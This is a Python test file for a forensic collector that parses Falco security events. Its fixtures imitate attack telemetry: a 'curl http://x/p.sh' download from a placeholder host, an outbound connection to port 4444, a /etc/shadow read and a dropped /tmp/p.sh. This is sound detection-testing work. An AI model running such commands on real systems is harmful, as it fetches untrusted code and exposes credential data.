"""TEST-ONLY: feeds hand-written lines in Falco's documented JSON layout to the parser. Proves parsing logic only;
real capture is shown by running Falco on Linux (simulations/run_attack.sh)."""
import json

from acquisition.falco_collector import FalcoCollector, normalize


def ev(rule, **fields):
    return {"rule": rule, "priority": "Notice", "time": "2026-11-18T10:00:18.123456789Z", "output_fields": fields}


def test_normalize_process():
    t, p = normalize(ev("FORENSIC Process Executed", **{"proc.pid": 101, "proc.ppid": 100, "proc.name": "curl",
                        "proc.exepath": "/usr/bin/curl", "proc.cmdline": "curl http://x/p.sh", "user.uid": 0, "container.id": "abcdef123456"}))
    assert t == "PROCESS" and p["pid"] == 101 and p["ppid"] == 100 and p["name"] == "curl"


def test_normalize_network_directions():
    t, p = normalize(ev("FORENSIC Outbound Connection", **{"proc.pid": 5, "fd.cip": "172.20.0.3", "fd.cport": 40000,
                        "fd.sip": "172.20.0.5", "fd.sport": 4444, "fd.l4proto": "tcp"}))
    assert (p["direction"], p["src_ip"], p["dst_ip"], p["dst_port"]) == ("outbound", "172.20.0.3", "172.20.0.5", 4444)
    t, p = normalize(ev("FORENSIC Inbound Connection", **{"fd.cip": "10.0.0.9", "fd.cport": 51000, "fd.sip": "172.20.0.5", "fd.sport": 80}))
    assert p["direction"] == "inbound" and p["src_ip"] == "10.0.0.9" and p["dst_port"] == 80


def test_normalize_file_ops():
    _, p = normalize(ev("FORENSIC File Write", **{"fd.name": "/tmp/x", "evt.arg.flags": "O_WRONLY|O_CREAT|O_TRUNC"}))
    assert p["operation"] == "create"
    _, p = normalize(ev("FORENSIC File Write", **{"fd.name": "/tmp/x", "evt.arg.flags": "O_WRONLY|O_APPEND"}))
    assert p["operation"] == "write"
    _, p = normalize(ev("FORENSIC File Delete", **{"fs.path.name": "/tmp/x"}))
    assert p["operation"] == "delete" and p["path"] == "/tmp/x"
    _, p = normalize(ev("FORENSIC Sensitive File Read", **{"fd.name": "/etc/shadow"}))
    assert p["operation"] == "read"
    assert normalize(ev("Some Default Falco Rule")) is None


class FakeApi:
    def __init__(self): self.calls, self.gaps = [], []
    def ingest(self, *a, **k): self.calls.append(a)
    def gap(self, *a, **k): self.gaps.append(a)


class FakeMon:
    def resolve(self, s): return "a" * 64 if s == "abcdef123456" else None
    def is_ignored(self, s): return False


class FakeArt:
    def __init__(self): self.files = []
    def on_file_event(self, *a): self.files.append(a)


def test_handle_line_routing_and_gaps():
    api, art = FakeApi(), FakeArt()
    c = FalcoCollector(api, FakeMon(), art)
    c.handle_line(json.dumps(ev("FORENSIC File Write", **{"container.id": "abcdef123456", "fd.name": "/tmp/p.sh",
                                                             "evt.arg.flags": "O_CREAT"})))
    assert api.calls and art.files and art.files[0][1] == "/tmp/p.sh"
    c.handle_line(json.dumps(ev("FORENSIC Process Executed", **{"container.id": "ffffffffffff", "proc.pid": 1})))
    assert len(api.gaps) == 1                      # unknown container -> recorded as a gap, not silently dropped
    c.handle_line("not json")
    assert len(api.gaps) == 2
    c.handle_line(json.dumps(ev("FORENSIC Process Executed", **{"container.id": "host"})))
    assert len(api.calls) == 1
